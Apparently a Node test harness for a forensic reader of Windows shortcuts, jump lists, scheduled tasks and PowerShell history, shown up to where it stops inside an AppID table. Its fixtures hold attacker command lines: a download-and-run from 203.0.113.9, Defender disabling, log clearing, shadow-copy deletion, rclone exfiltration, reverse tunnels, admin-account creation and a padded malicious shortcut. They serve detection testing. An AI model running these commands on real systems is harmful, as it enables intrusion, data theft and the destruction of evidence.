// Runs docs/evidence/links.js in Node on made-up shortcuts, jump lists, tasks and PowerShell history, and
// prints what it read, as JSON. tests/test_evidence_links.py reads it. Every name, path and machine here is made up.
// Usage: node evidence_links.js <repo> cases                 every made-up file and what the reader makes of it
//        node evidence_links.js <repo> looks                each kind opened for a person: its rows, search, filters, order and pages
//        node evidence_links.js <repo> programs              is each jump list AppID in the reader's table the checksum of its program?
//        node evidence_links.js <repo> damaged               cut short, scrambled and looping files: nothing may hang or crash
//        node evidence_links.js <repo> fixtures [write]      are tests/data/links the bytes the maker writes now? (write: write them)
//        node evidence_links.js <repo> write <folder>        write made-up files of every kind, and print what Windows should find in each
//        node evidence_links.js <repo> read <file> <name> <folder> [created] [modified]   read one file on disk
const path = require("path"), fs = require("fs");
const [root, what, ...rest] = process.argv.slice(2);
if (+process.versions.node.split(".")[0] < 20) process.exit(3);
global.window = {};
require(path.resolve(root, "docs", "evidence", "links.js"));
require(path.resolve(root, "docs", "evidence", "links.make.js"));
// As the worker gets them: from their text alone.
const R = new Function("return (" + window.TRAWL_READERS.links.toString() + ")()")();
const M = new Function("return (" + window.TRAWL_MAKERS.links.toString() + ")()")();

const at = (text) => Date.parse(text.replace(" ", "T") + "Z") / 1000;
const T = at("2026-03-12 23:40:00");
const HOME = "Users\\j.example\\AppData\\Roaming\\Microsoft\\Windows\\", RECENT = HOME + "Recent", TASKS = "Windows\\System32\\Tasks";
const where = (name, folder, created, modified, user) => ({ path: "C/" + (folder ? folder.replace(/\\/g, "/") + "/" : "") + name, folder, name, size: 0, user: user === undefined ? "j.example" : user, created: created || 0, modified: modified || 0 });
const ENCODED = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA";

// The files kept in tests/data/links: what the maker writes, checked by hand against Windows itself.
const JUMPS = [
  { path: "C:\\Users\\j.example\\Documents\\notes.txt", t: T, count: 3, machine: "ws01", created: T - 86400, modified: T - 60, size: 812 },
  { path: "E:\\Payroll\\staff-list.xlsx", t: T - 600, count: 1, machine: "ws01", drive: "removable", label: "BACKUP", serial: "1A2B-3C4D", pinned: true },
  { path: "\\\\FS01\\Finance\\Budget\\2026.xlsx", t: T - 7200, count: 12, machine: "fs01", share: "\\\\FS01\\Finance" },
];
const TASK = { name: "Updater", date: T, author: "FS01\\j.example", command: "C:\\Users\\Public\\rclone.exe", args: "copy D:\\Shares remote:backup", runAs: "SYSTEM", hidden: true, trigger: "logon" };
const LINKS = {
  "staff-list.xlsx.lnk": { target: "E:\\Payroll\\staff-list.xlsx", created: T - 200000, modified: T - 3600, accessed: T, size: 48200, drive: "removable", label: "BACKUP", serial: "1A2B-3C4D", machine: "ws01" },
  "2026.xlsx.lnk": { target: "\\\\FS01\\Finance\\Budget\\2026.xlsx", share: "\\\\FS01\\Finance", machine: "fs01", modified: T - 7200, size: 20480 },
  "Updater.lnk": { target: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", args: "-NoProfile -File C:\\Users\\Public\\update.ps1", name: "Updater", machine: "ws01" },
};
// Two that are only ever made in memory. A virus scanner removes a shortcut like these from a disk: Microsoft
// Defender calls the one with padded arguments Exploit:Win32/Kloshag, and takes it within seconds.
const HIDDEN = { ...LINKS["Updater.lnk"], args: "-nop -w hidden -enc " + ENCODED };
const PADDED = { target: "C:\\Windows\\System32\\cmd.exe", args: " ".repeat(300) + "/c calc.exe" };
const FIXTURES = {
  ...Object.fromEntries(Object.entries(LINKS).map(([name, link]) => [name, () => M.shortcut(link)])),
  "9b9cdc69c1c24e2b.automaticDestinations-ms": () => M.jumpList({ entries: JUMPS }),
  Updater: () => M.task(TASK),
};
// More of each kind, for the checks against Windows itself.
const MORE_LINKS = {
  "mapped.lnk": { target: "Z:\\Budget\\2026 Überblick.xlsx", share: "\\\\FS01\\Finance" },
  "folder.lnk": { target: "D:\\Projekte\\Übersicht 2026\\", label: "Dätä", serial: 0xdeadbeef, created: T - 9000 },
  "cd.lnk": { target: "F:\\setup.exe", drive: "cd", label: "INSTALL" },
  "deep share.lnk": { target: "\\\\fs01.example.internal\\Staff Files$\\HR\\2026\\Leavers & joiners (final).docx", name: "A made-up shortcut" },
  "with an icon.lnk": { target: "C:\\Users\\Public\\Documents\\rota.docx", icon: "C:\\Windows\\System32\\shell32.dll", iconIndex: 4, show: 7, record: 48211, sequence: 3, machine: "ws01", mac: "02:00:5E:00:53:01", seen: T - 500000 },
};
const MANY = Array.from({ length: 300 }, (_, i) => ({ path: `C:\\Users\\j.example\\Documents\\Project ${i % 7}\\report ${i}.docx`, t: T - i * 97, count: 1 + (i % 9), machine: "ws01", args: i === 17 ? "x".repeat(3000) : "" }));
const JUMP_FILES = {
  "9b9cdc69c1c24e2b.automaticDestinations-ms": { entries: JUMPS }, "many.automaticDestinations-ms": { entries: MANY },
  "seven.automaticDestinations-ms": { version: 1, entries: JUMPS }, "eleven.automaticDestinations-ms": { version: 6, entries: JUMPS.map((e, i) => ({ ...e, more: i === 1 ? 2208 : 0 })) },
};
const TASK_FILES = {
  Updater: TASK,
  Sync: { ...TASK, name: "Sync", date: 0, author: "Example Software Ltd", runAs: "FS01\\svc-backup", hidden: false, trigger: { kind: "daily", at: at("2026-03-13 02:00:00"), every: 15 } },
  Once: { ...TASK, name: "Once", trigger: "once", args: "" }, Startup: { ...TASK, name: "Startup", trigger: "startup", runAs: "NETWORK SERVICE" },
  Bare: { name: "Bare", command: "C:\\Program Files\\Example & Co\\run <1>.exe", args: "/a \"b c\" & d" },
};

// A custom jump list, put together here from the maker's shortcuts: the header, each category (its kind, its
// name, how many shortcuts, then each with the shortcut class id in front) and the mark that ends it.
function customList(categories) {
  const n32 = (v) => Uint8Array.of(v & 255, (v >>> 8) & 255, (v >>> 16) & 255, (v >>> 24) & 255), parts = [n32(2), n32(categories.length), n32(0)];
  const CLSID = Uint8Array.of(1, 0x14, 2, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46);
  for (const c of categories) {
    parts.push(n32(c.name ? 0 : 2));
    if (c.name) parts.push(Uint8Array.of(c.name.length & 255, c.name.length >> 8), new Uint8Array(Buffer.from(c.name, "utf16le")));
    parts.push(n32(c.links.length));
    for (const link of c.links) parts.push(CLSID, M.shortcut(link));
    parts.push(Uint8Array.of(0xab, 0xfb, 0xbf, 0xba));
  }
  return new Uint8Array(Buffer.concat(parts));
}
const CHROME = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe";
const CUSTOM = () => customList([
  { name: "Most visited", links: [{ target: CHROME, args: "https://intranet.example/payroll", name: "Payroll - Example Intranet" }, { target: CHROME, args: "https://files.example/upload", name: "Upload - Example Files" }] },
  { links: [{ target: CHROME, args: "--incognito", name: "@chrome.dll,-1001" }] },
]);

const HISTORY = [
  "whoami", "Get-ChildItem C:\\Users\\Public",
  "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')",
  "iwr https://files.example/tool.zip -OutFile C:\\Users\\Public\\tool.zip",
  "powershell -nop -w hidden -ExecutionPolicy Bypass -enc " + ENCODED,
  "$s = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b))",
  "Set-MpPreference -DisableRealtimeMonitoring $true",
  "Add-MpPreference -ExclusionPath C:\\Users\\Public",
  "wevtutil cl Security", "Clear-EventLog -LogName System",
  "vssadmin delete shadows /all /quiet", "Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }",
  ".\\rclone.exe copy D:\\Shares remote:backup", "C:\\Users\\Public\\ngrok.exe tcp 3389", "plink -R 4444:127.0.0.1:3389 user@203.0.113.9",
  "net user support Example-Passw0rd /add", "net localgroup administrators support /add", "Add-LocalGroupMember -Group Administrators -Member support",
  "Remove-Item (Get-PSReadlineOption).HistorySavePath",
  "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5", "Get-Help Set-ExecutionPolicy -Examples", "ping fs01",
];
const text = (lines) => new Uint8Array(Buffer.from(lines.join("\r\n") + "\r\n", "utf8"));

// A task that starts a part of Windows, not a program, as most of Windows' own tasks do. In UTF-8 with no byte order mark.
const HANDLER = text(["<?xml version=\"1.0\" encoding=\"UTF-8\"?>", "<!-- a made-up task -->", "<Task version=\"1.6\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">",
  "  <RegistrationInfo><Author>$(@%SystemRoot%\\system32\\example.dll,-600)</Author><URI>\\Microsoft\\Windows\\Example\\Tidy</URI></RegistrationInfo>",
  "  <Triggers><WnfStateChangeTrigger><StateName>7508BCA3380C960C</StateName></WnfStateChangeTrigger><IdleTrigger /></Triggers>",
  "  <Principals><Principal id=\"LocalSystem\"><GroupId>S-1-5-32-545</GroupId></Principal></Principals>",
  "  <Settings><Enabled>false</Enabled></Settings>", "  <Actions Context=\"LocalSystem\"><ComHandler><ClassId>{11111111-2222-3333-4444-555555555555}</ClassId></ComHandler></Actions>", "</Task>"]);

function cases() {
  const read = (bytes, w) => R.read(bytes, w), out = {};
  const made = Object.fromEntries(Object.entries(FIXTURES).map(([name, make]) => [name, make()]));
  // Shortcuts.
  out.recent = read(made["staff-list.xlsx.lnk"], where("staff-list.xlsx.lnk", RECENT, T - 86400, T));
  out.once = read(made["staff-list.xlsx.lnk"], where("staff-list.xlsx.lnk", RECENT, T, T));
  out.onlyMade = read(made["staff-list.xlsx.lnk"], where("staff-list.xlsx.lnk", RECENT, T - 86400, 0));
  out.share = read(made["2026.xlsx.lnk"], where("2026.xlsx.lnk", HOME + "Office\\Recent", 0, 0));
  out.startup = read(M.shortcut(HIDDEN), where("Updater.lnk", HOME + "Start Menu\\Programs\\Startup", T, T));
  out.desktop = read(M.shortcut(HIDDEN), where("Updater.lnk", "Users\\j.example\\Desktop", T - 500, T));
  out.desktopNoTimes = read(M.shortcut(HIDDEN), where("Updater.lnk", "Users\\j.example\\Desktop", 0, 0));
  out.script = read(made["Updater.lnk"], where("Updater.lnk", HOME + "Start Menu\\Programs\\Startup", T, T));
  out.mapped = read(M.shortcut(MORE_LINKS["mapped.lnk"]), where("x.lnk", RECENT, 0, T));
  out.folder = read(M.shortcut(MORE_LINKS["folder.lnk"]), where("x.lnk", RECENT, 0, T));
  out.cd = read(M.shortcut(MORE_LINKS["cd.lnk"]), where("x.lnk", RECENT, 0, T));
  out.padded = read(M.shortcut(PADDED), where("Invoice.pdf.lnk", "Users\\j.example\\Downloads", T, T));
  out.deepShare = read(M.shortcut(MORE_LINKS["deep share.lnk"]), where("x.lnk", RECENT, 0, T));
  out.noWhere = read(made["staff-list.xlsx.lnk"]);
  // Jump lists, in each version of the list of entries.
  const jumpName = "9b9cdc69c1c24e2b.automaticDestinations-ms", AUTO = RECENT + "\\AutomaticDestinations";
  out.jump = read(made[jumpName], where(jumpName, AUTO, T - 999999, T));
  for (const version of [1, 3, 6]) out["jump" + version] = read(M.jumpList({ ...JUMP_FILES["eleven.automaticDestinations-ms"], version }), where(jumpName, AUTO, 0, T));
  out.jumpUnknown = read(made[jumpName], where("00aabbccddeeff11.automaticDestinations-ms", AUTO, 0, T));
  out.jumpOtherName = read(made[jumpName], where("copy of a jump list.bin", "Users\\j.example\\Desktop", 0, T));
  out.jumpEmpty = read(M.jumpList({ entries: [] }), where(jumpName, AUTO, 0, T));
  out.jumpNoTime = read(M.jumpList({ entries: [{ path: "C:\\Users\\j.example\\Documents\\undated.txt", t: 0 }] }), where(jumpName, AUTO, 0, T));
  out.jumpMany = read(M.jumpList({ entries: MANY }), where(jumpName, AUTO, 0, T));
  out.jumpMany = { what: out.jumpMany.what, records: out.jumpMany.records, events: out.jumpMany.events.length, from: out.jumpMany.from, to: out.jumpMany.to, last: out.jumpMany.events[299], notes: out.jumpMany.notes };
  // A custom jump list.
  out.custom = read(CUSTOM(), where("5d696d521de238c3.customDestinations-ms", RECENT + "\\CustomDestinations", 0, T));
  out.customOtherName = read(CUSTOM(), where("something.bin", "", 0, 0));
  out.customEmpty = read(customList([]), where("5d696d521de238c3.customDestinations-ms", RECENT + "\\CustomDestinations", 0, T));
  // Scheduled tasks.
  out.task = read(made.Updater, where("Updater", TASKS, T, T, ""));
  out.taskDeep = read(M.task(TASK_FILES.Sync), where("Sync", TASKS + "\\Example\\Backup", 0, 0, ""));
  out.taskOnce = read(M.task(TASK_FILES.Once), where("task.xml", "Users\\Public", 0, 0, ""));
  out.taskStartup = read(M.task(TASK_FILES.Startup), where("Startup", TASKS, 0, 0, ""));
  out.taskBare = read(M.task(TASK_FILES.Bare), where("Bare", TASKS, 0, 0, ""));
  out.taskHandler = read(HANDLER, where("Tidy", TASKS + "\\Microsoft\\Windows\\Example", 0, 0, ""));
  out.taskZone = read(text(["<Task xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\"><RegistrationInfo><Date>2026-03-12T23:40:00.1234567+01:00</Date></RegistrationInfo>",
    "<Actions><Exec><Command>&quot;C:\\Program Files\\Example &amp; Co\\run.exe&quot;</Command><Arguments><![CDATA[/a <b>]]></Arguments></Exec></Actions></Task>"]), where("Zoned", TASKS, 0, 0, ""));
  // PowerShell history.
  const PS = HOME + "PowerShell\\PSReadLine";
  out.history = read(text(HISTORY), where("ConsoleHost_history.txt", PS, T - 5000, T));
  out.historyLong = read(text(["net user early Example-Passw0rd /add", ...Array.from({ length: 450 }, (_, i) => "Get-Date # " + i), "Write-Output " + "x".repeat(900), "wevtutil cl System"]), where("ConsoleHost_history.txt", PS, 0, T));
  out.historyLong.lists = out.historyLong.lists.map((l) => ({ title: l.title, t: l.t, count: l.rows.length, first: l.rows.slice(0, 3), longest: Math.max(...l.rows.map((r) => r.text.length)), last: l.rows[l.rows.length - 1] }));
  out.historyOtherHost = read(text(["whoami"]), where("Visual Studio Code Host_history.txt", PS, 0, T));
  out.historyEmpty = read(new Uint8Array(Buffer.from("\r\n\r\n   \r\n")), where("ConsoleHost_history.txt", PS, 0, T));
  out.historyWide = read(new Uint8Array(Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from("whoami\r\nwevtutil cl Security\r\n", "utf16le")])), where("ConsoleHost_history.txt", PS, 0, T));
  // Things that are none of these.
  out.nulls = {
    empty: read(new Uint8Array(0), where("x.lnk", RECENT)), textFile: read(text(["just some words"]), where("notes.txt", "Users\\j.example\\Documents")),
    wrongLnk: read(text(["not a shortcut at all, though it is named like one"]), where("x.lnk", RECENT)), wrongJump: read(text(["not a jump list"]), where("9b9cdc69c1c24e2b.automaticDestinations-ms", RECENT)),
    otherXml: read(text(["<?xml version=\"1.0\"?>", "<Project><Target><Task Name=\"x\" /></Target></Project>"]), where("build.xml", "Users\\j.example\\src")),
    notXml: read(text(["Task: buy milk"]), where("Updater", TASKS)), png: read(Uint8Array.of(0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13), where("x.png", "")),
    historyOfSomethingElse: read(text(["whoami"]), where("bash_history.txt", "Users\\j.example")), binaryHistory: read(new Uint8Array(600), where("ConsoleHost_history.txt", PS)),
  };
  return out;
}

// ---- opening one file
// Every secret below is made up, and none may come back from read() or look().
const SECRETS = ["Example-Passw0rd", "Winter-Example-26", "hunter2example", "sk-example-0123456789abcdef", "exampletokenvalue99"];
const DECODES = "IEX (New-Object Net.WebClient)", B64 = Buffer.from(DECODES, "utf16le").toString("base64");
// Every field a shortcut can hold. The card is one of the addresses kept for examples (RFC 7042), with the bit set that says it was given out locally.
const FULL = { ...LINKS["staff-list.xlsx.lnk"], args: "--api-key sk-example-0123456789abcdef /p:hunter2example --open", name: "Pay list", icon: "C:\\Windows\\System32\\shell32.dll", iconIndex: 4, show: 7, admin: true,
  record: 48211, sequence: 3, mac: "02:00:5E:00:53:01", seen: T - 500000, movedFrom: true };
const XML = (inside, top) => text(["<?xml version=\"1.0\" encoding=\"UTF-8\"?>", "<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">", ...(top || []), "  <Actions>", ...inside, "  </Actions>", "</Task>"]);
const SECRET_TASK = XML(["    <Exec><Command>C:\\Tools\\sync.exe</Command><Arguments>--user svc --password Winter-Example-26 --quiet</Arguments></Exec>", "    <Exec><Command>net.exe</Command><Arguments>user helper Example-Passw0rd /add</Arguments></Exec>",
  "    <Exec><Command>powershell.exe</Command><Arguments>-NoProfile -enc " + B64 + "</Arguments></Exec>"], ["  <RegistrationInfo><Description>Signs in with password=hunter2example</Description></RegistrationInfo>", "  <Principals><Principal id=\"A\"><UserId>FS01\\svc</UserId><LogonType>Password</LogonType></Principal></Principals>"]);
const SECRET_HISTORY = ["whoami", "", "net use Z: \\\\FS01\\Finance /user:svc Example-Passw0rd", "$p = ConvertTo-SecureString 'Winter-Example-26' -AsPlainText -Force", "curl.exe -H 'Authorization: Bearer exampletokenvalue99' https://files.example/a",
  "powershell -EncodedCommand " + B64, ".\\tool.exe --api-key sk-example-0123456789abcdef /p:hunter2example", "Get-Help about_Passwords", "wevtutil cl Security"];
const COM = () => text(["<Task xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\"><Actions><ComHandler><ClassId>{11111111-2222-3333-4444-555555555555}</ClassId></ComHandler></Actions></Task>"]);

function looks() {
  const out = {}, open = (bytes, w) => { const got = R.look(bytes, w); return got && got.view; }, AUTO = RECENT + "\\AutomaticDestinations", jumpName = "9b9cdc69c1c24e2b.automaticDestinations-ms", PS = HOME + "PowerShell\\PSReadLine";
  out.shortcut = open(M.shortcut(FULL), where("staff-list.xlsx.lnk", RECENT, T - 86400, T))({});
  out.plain = open(FIXTURES["staff-list.xlsx.lnk"](), where("x.lnk", "Users\\j.example\\Desktop", 0, T))({});
  out.encodedLink = open(M.shortcut({ ...HIDDEN, args: "-nop -enc " + B64 }), where("x.lnk", "", 0, 0))({});
  out.shareLink = open(M.shortcut(MORE_LINKS["mapped.lnk"]), where("x.lnk", "", 0, 0))({});
  // A jump list: the whole of it, then each thing a person can ask of it.
  const jump = open(M.jumpList({ entries: JUMPS }), where(jumpName, AUTO, 0, T));
  out.jump = jump({});
  out.jumpFind = jump({ q: "PAYROLL" });
  out.jumpFilter = jump({ filters: { machine: ["ws01"] } });
  out.jumpTwo = jump({ filters: { machine: ["ws01"], drive: ["A removable drive"] } });
  out.jumpSort = jump({ sort: "count", desc: false });
  out.jumpNoSuch = jump({ sort: "nothing", filters: { nothing: ["x"], machine: "ws01" }, offset: -5, limit: "many" });
  const many = open(M.jumpList({ entries: MANY }), where(jumpName, AUTO, 0, T));
  out.many = [{}, { offset: 200 }, { offset: 299, limit: 50 }, { offset: 5000 }, { limit: 5000 }, { limit: 0 }].map((ask) => { const v = many(ask); return { total: v.total, n: v.rows.length, first: v.rows[0] && v.rows[0].cells[1] }; });
  out.manyLong = many({ q: "report 17.docx" });
  out.jumpUnknown = open(M.jumpList({ entries: JUMPS }), where("00aabbccddeeff11.automaticDestinations-ms", AUTO, 0, T))({});
  out.jumpEmpty = open(M.jumpList({ entries: [] }), where(jumpName, AUTO, 0, T))({});
  out.custom = open(CUSTOM(), where("5d696d521de238c3.customDestinations-ms", RECENT + "\\CustomDestinations", 0, T))({});
  out.customUnknown = open(CUSTOM(), where("00aabbccddeeff11.customDestinations-ms", RECENT + "\\CustomDestinations", 0, T))({});
  // Tasks.
  const task = open(FIXTURES.Updater(), where("Updater", TASKS, T, T, ""));
  out.task = task({});
  out.taskFile = task({ at: "xml" });
  out.taskFind = task({ q: "rclone" });
  const handler = where("Tidy", TASKS + "\\Microsoft\\Windows\\Example", 0, 0, "");
  out.taskHandler = open(HANDLER, handler)({});
  out.taskOneLine = open(COM(), handler)({ at: "xml" });
  const secret = open(SECRET_TASK, where("Sync", TASKS, 0, 0, ""));
  out.secretTask = secret({});
  out.secretTaskFile = secret({ at: "xml" });
  out.secretTaskRead = R.read(SECRET_TASK, where("Sync", TASKS, 0, 0, ""));
  // A part of Windows with no date: said in task, with nothing to say about each of two hundred of them.
  out.comWindows = R.read(COM(), handler);
  out.comElsewhere = R.read(COM(), where("Mine", TASKS + "\\Example", 0, 0, ""));
  out.nothing = R.read(XML([]), where("Empty", TASKS, 0, 0, ""));
  // History.
  const history = open(text(SECRET_HISTORY), where("ConsoleHost_history.txt", PS, 0, T));
  out.history = history({});
  out.historyMarked = history({ filters: { marked: ["yes"] } });
  out.historyFind = history({ q: "FS01" });
  out.historyFindSecret = history({ q: "Example-Passw0rd" }).total;
  out.historyRead = R.read(text(SECRET_HISTORY), where("ConsoleHost_history.txt", PS, 0, T));
  out.historyOldest = history({ sort: "n", desc: false, limit: 1 }).rows[0].cells;
  out.historyEmpty = open(text(["", "", "  "]), where("ConsoleHost_history.txt", PS, 0, T))({});
  // A web page's shortcut: Windows keeps the address in the list of ids and nowhere else.
  const address = "https://intranet.example/payroll?token=exampletokenvalue99", n16 = (v) => [v & 255, v >> 8], wide = [...Buffer.from(address + "\0", "utf16le")], page = new Uint8Array(M.shortcut({ target: "C:\\x.txt" }).subarray(0, 76));
  const item = [0x61, 0x80, ...n16(0), ...n16(0), ...wide], ids = [...n16(20), 0x1f, 0x68, 0x80, 0x53, 0x1c, 0x87, 0xa0, 0x42, 0x69, 0x10, 0xa2, 0xea, 8, 0, 0x2b, 0x30, 0x30, 0x9d, ...n16(item.length + 2), ...item, 0, 0];
  page.set([0x81, 0, 0, 0], 20);
  const web = Uint8Array.from([...page, ...n16(ids.length), ...ids, 0, 0, 0, 0]);
  out.web = R.read(web, where("https--intranet.example-payroll&token=exampletokenvalue99.lnk", RECENT, T - 60, T));
  out.webLook = open(web, where("intranet.lnk", RECENT, T - 60, T))({});
  // The files as they are given to read() are not changed, and what is not one of these opens as nothing.
  out.nulls = [R.look(new Uint8Array(0), where("x.lnk", RECENT)), R.look(text(["just some words"]), where("notes.txt", "")), R.look(text(["not a jump list"]), where(jumpName, AUTO))];
  out.leaks = SECRETS.filter((s) => JSON.stringify(out).includes(s));
  return out;
}

// ---- the table of programs
// A jump list's AppID is a CRC-64 (as Windows' own, polynomial 0x92C64265D32139A4 reflected) of the program's
// path in upper case, with the folders Windows knows written as their ids, or of the name the program gives
// itself. So the table can be checked without a copy of any of these programs.
function appId(textOf) {
  const table = [];
  for (let i = 0n; i < 256n; i++) { let c = i; for (let j = 0; j < 8; j++) c = c & 1n ? (c >> 1n) ^ 0x92c64265d32139a4n : c >> 1n; table.push(c); }
  let crc = 0xffffffffffffffffn;
  for (const x of Buffer.from(textOf.toUpperCase(), "utf16le")) crc = table[Number((crc ^ BigInt(x)) & 0xffn)] ^ (crc >> 8n);
  return crc.toString(16);
}
function programs() {
  const SYS = "{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}", SYS86 = "{D65231B0-B2F1-4857-A4CE-A8E7C6EA7D27}", WIN = "{F38BF404-1D43-42F2-9305-67DE0B28FC23}",
    PF = "{6D809377-6AF0-444B-8957-A3773F02200E}", PF86 = "{7C5A40EF-A0FB-4BFC-874A-C0F2E0B9FA8E}", OFFICE = PF86 + "\\Microsoft Office\\Office";
  const KNOWN = [
    ["Microsoft.Windows.Explorer", "File Explorer"], [WIN + "\\explorer.exe", "File Explorer"], ["Microsoft.Windows.ControlPanel", "Control Panel"],
    [SYS + "\\notepad.exe", "Notepad"], [SYS86 + "\\notepad.exe", "Notepad"], ["Microsoft.WindowsNotepad_8wekyb3d8bbwe!App", "Notepad"],
    [PF + "\\Windows NT\\Accessories\\wordpad.exe", "WordPad"], [SYS + "\\mspaint.exe", "Paint"], [SYS + "\\SnippingTool.exe", "Snipping Tool"],
    ["Microsoft.Windows.Photos_8wekyb3d8bbwe!App", "Photos"], ["Microsoft.Windows.MediaPlayer32", "Windows Media Player"], ["Microsoft.Windows.RemoteDesktop", "Remote Desktop"],
    [SYS + "\\WindowsPowerShell\\v1.0\\powershell.exe", "Windows PowerShell"], [SYS86 + "\\WindowsPowerShell\\v1.0\\powershell.exe", "Windows PowerShell"],
    ["Microsoft.Office.WINWORD.EXE.15", "Word"], [OFFICE + "16\\WINWORD.EXE", "Word 2016"], [OFFICE + "15\\WINWORD.EXE", "Word 2013"], [OFFICE + "14\\WINWORD.EXE", "Word 2010"],
    [PF + "\\Microsoft Office\\Office14\\WINWORD.EXE", "Word 2010"], [OFFICE + "12\\WINWORD.EXE", "Word 2007"],
    ["Microsoft.Office.EXCEL.EXE.15", "Excel"], [OFFICE + "15\\EXCEL.EXE", "Excel 2013"], [OFFICE + "14\\EXCEL.EXE", "Excel 2010"], [PF + "\\Microsoft Office\\Office14\\EXCEL.EXE", "Excel 2010"], [OFFICE + "12\\EXCEL.EXE", "Excel 2007"],
    ["Microsoft.Office.POWERPNT.EXE.15", "PowerPoint"], [OFFICE + "14\\POWERPNT.EXE", "PowerPoint 2010"], [OFFICE + "12\\POWERPNT.EXE", "PowerPoint 2007"],
    ["Microsoft.Office.OUTLOOK.EXE.15", "Outlook"], [OFFICE + "14\\OUTLOOK.EXE", "Outlook 2010"], ["Microsoft.Office.ONENOTE.EXE.15", "OneNote"], ["Microsoft.Office.MSACCESS.EXE.15", "Access"],
    ["Chrome", "Google Chrome"], ["MSEdge", "Microsoft Edge"], ["Microsoft.MicrosoftEdge_8wekyb3d8bbwe!MicrosoftEdge", "Microsoft Edge"], ["Microsoft.InternetExplorer.Default", "Internet Explorer"],
    ["308046B0AF4A39CB", "Firefox"], ["E7CF176E110C211B", "Firefox"], [PF86 + "\\Mozilla Firefox\\firefox.exe", "Firefox"], [PF86 + "\\Opera\\opera.exe", "Opera"],
    [PF + "\\7-Zip\\7zFM.exe", "7-Zip"], [PF86 + "\\7-Zip\\7zFM.exe", "7-Zip"], [PF + "\\WinRAR\\WinRAR.exe", "WinRAR"], [PF86 + "\\WinRAR\\WinRAR.exe", "WinRAR"], [PF86 + "\\WinZip\\WINZIP32.EXE", "WinZip"],
    [PF86 + "\\Adobe\\Acrobat Reader DC\\Reader\\AcroRd32.exe", "Adobe Acrobat Reader"], [PF + "\\Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe", "Adobe Acrobat"],
    [PF86 + "\\Adobe\\Reader 9.0\\Reader\\AcroRd32.exe", "Adobe Reader"], [PF86 + "\\Adobe\\Reader 10.0\\Reader\\AcroRd32.exe", "Adobe Reader"], [PF86 + "\\Adobe\\Reader 11.0\\Reader\\AcroRd32.exe", "Adobe Reader"],
    [PF86 + "\\VideoLAN\\VLC\\vlc.exe", "VLC media player"], [PF + "\\VideoLAN\\VLC\\vlc.exe", "VLC media player"], [PF + "\\Notepad++\\notepad++.exe", "Notepad++"], [PF86 + "\\Notepad++\\notepad++.exe", "Notepad++"],
    ["Microsoft.VisualStudioCode", "Visual Studio Code"], ["SimonTatham.PuTTY", "PuTTY"], [PF86 + "\\WinSCP\\WinSCP.exe", "WinSCP"], ["FileZilla.Client.AppID", "FileZilla"], [PF86 + "\\TeamViewer\\TeamViewer.exe", "TeamViewer"],
    ["Microsoft.WindowsCalculator_8wekyb3d8bbwe!App", "Calculator"], ["Microsoft.WindowsStore_8wekyb3d8bbwe!App", "Microsoft Store"], ["Microsoft.ScreenSketch_8wekyb3d8bbwe!App", "Snipping Tool"],
    ["Microsoft.WindowsTerminal_8wekyb3d8bbwe!App", "Windows Terminal"], ["Microsoft.PowerShell_8wekyb3d8bbwe!App", "PowerShell"], ["Microsoft.Paint_8wekyb3d8bbwe!App", "Paint"],
    ["Microsoft.MSPaint_8wekyb3d8bbwe!Microsoft.MSPaint", "Paint 3D"], ["Microsoft.ZuneMusic_8wekyb3d8bbwe!Microsoft.ZuneMusic", "Media Player"],
    ["Microsoft.ZuneVideo_8wekyb3d8bbwe!Microsoft.ZuneVideo", "Films & TV"], ["Microsoft.XboxGamingOverlay_8wekyb3d8bbwe!App", "Game Bar"],
    ["Microsoft.GamingApp_8wekyb3d8bbwe!Microsoft.Xbox.App", "Xbox"], ["windows.immersivecontrolpanel_cw5n1h2txyewy!microsoft.windows.immersivecontrolpanel", "Settings"],
    ["Microsoft.SecHealthUI_8wekyb3d8bbwe!SecHealthUI", "Windows Security"], ["Microsoft.Windows.SecHealthUI_cw5n1h2txyewy!SecHealthUI", "Windows Security"],
    ["Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe!App", "Sticky Notes"], ["Microsoft.WindowsAlarms_8wekyb3d8bbwe!App", "Clock"], ["Microsoft.WindowsCamera_8wekyb3d8bbwe!App", "Camera"],
    ["Microsoft.WindowsSoundRecorder_8wekyb3d8bbwe!App", "Sound Recorder"], ["Microsoft.WindowsMaps_8wekyb3d8bbwe!App", "Maps"], ["Microsoft.Todos_8wekyb3d8bbwe!App", "Microsoft To Do"],
    ["Microsoft.YourPhone_8wekyb3d8bbwe!App", "Phone Link"], ["Microsoft.WindowsFeedbackHub_8wekyb3d8bbwe!App", "Feedback Hub"],
    ["microsoft.windowscommunicationsapps_8wekyb3d8bbwe!microsoft.windowslive.mail", "Mail"], ["microsoft.windowscommunicationsapps_8wekyb3d8bbwe!microsoft.windowslive.calendar", "Calendar"],
    ["Microsoft.OutlookForWindows_8wekyb3d8bbwe!Microsoft.OutlookforWindows", "Outlook"], ["Microsoft.Office.OneNote_8wekyb3d8bbwe!microsoft.onenoteim", "OneNote"],
    ["Microsoft.MicrosoftOfficeHub_8wekyb3d8bbwe!Microsoft.MicrosoftOfficeHub", "Microsoft 365"], ["MSTeams_8wekyb3d8bbwe!MSTeams", "Microsoft Teams"], ["com.squirrel.Teams.Teams", "Microsoft Teams"],
    ["Microsoft.Copilot_8wekyb3d8bbwe!App", "Copilot"], ["Microsoft.SkypeApp_kzf8qxf38zg5c!App", "Skype"], ["Microsoft.SkyDrive.Desktop", "OneDrive"],
    ["Microsoft.VisualStudioCodeInsiders", "Visual Studio Code"], ["com.squirrel.Discord.Discord", "Discord"], ["com.squirrel.slack.slack", "Slack"],
